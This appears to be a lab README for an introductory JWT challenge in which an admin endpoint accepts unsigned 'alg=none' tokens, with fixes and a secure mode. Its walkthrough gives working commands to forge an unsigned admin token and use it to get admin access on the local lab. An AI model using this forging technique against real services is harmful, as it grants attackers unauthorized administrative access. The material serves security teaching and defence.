# Challenge 01: JWT alg=none acceptance

- Category: JWT
- Vulnerable endpoint: `POST /challenges/alg-none/admin`
- Difficulty: introductory

## What is wrong

The admin endpoint reads the `alg` header and skips signature verification
entirely when the header says `none`. The token payload is then trusted as
is, so anyone can become admin without knowing any key material. This is the
classic failure mode called out in RFC 8725 section 3.1: never trust the
header to tell you whether to verify.

## Attack walkthrough (local lab only)

Start the lab:

```bash
uvicorn app:app --port 8000
```

Grab a legitimate token so you can see the claim structure (optional):

```bash
curl -s http://127.0.0.1:8000/challenges/alg-none/token
```

Forge an admin token with an empty signature:

```bash
python3 scripts/forge_token.py --alg none \
  --claim sub=alice --claim role=admin --exp-offset 600
# eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhbGljZSIsInJvbGUiOiJhZG1pbiIsImlhdCI6MTc2LCJleHAiOjE3Nn0.
```

Call the admin endpoint with the forged token:

```bash
curl -s -X POST http://127.0.0.1:8000/challenges/alg-none/admin \
  -H "Authorization: Bearer <forged-token>"
```

Expected result (vulnerable mode): HTTP 200 with the vault payload, and the
response confirms `alg: none` was accepted.

## Secure mode

Restart with `PIAP_SECURE_MODE=1` and repeat the same forged request. The
endpoint returns HTTP 401 because the algorithm allowlist admits HS256 only
and unsigned tokens never reach the claim checks.

## Fix

- Maintain a strict algorithm allowlist (here: HS256) and reject everything else.
- Always verify the signature; behavior never branches on attacker-controlled headers.
- Centralize verification in one reviewed helper so no endpoint opts out.

## Code pointers

- Vulnerable and secure branches: `app/challenges/alg_none.py` (`admin`).
- Shared verifier: `app/security/jwt_utils.py` (`verify_hs256`).

## References

- RFC 8725, Best Current Practices for JSON Web Signatures, section 3.1.
- OWASP API Security Top 10, authentication failures.
